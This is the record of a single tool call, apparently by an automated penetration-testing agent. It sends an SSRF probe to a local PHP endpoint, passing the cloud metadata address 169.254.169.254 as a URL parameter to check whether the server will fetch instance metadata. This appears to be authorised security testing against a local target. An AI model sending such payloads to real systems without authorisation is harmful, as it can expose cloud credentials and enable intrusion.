# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe response time and body for cloud metadata or SSRF indicators","directly_call_identifier":"ssrf_cloud_metadata_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"url=http://169.254.169.254/latest/meta-data/","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

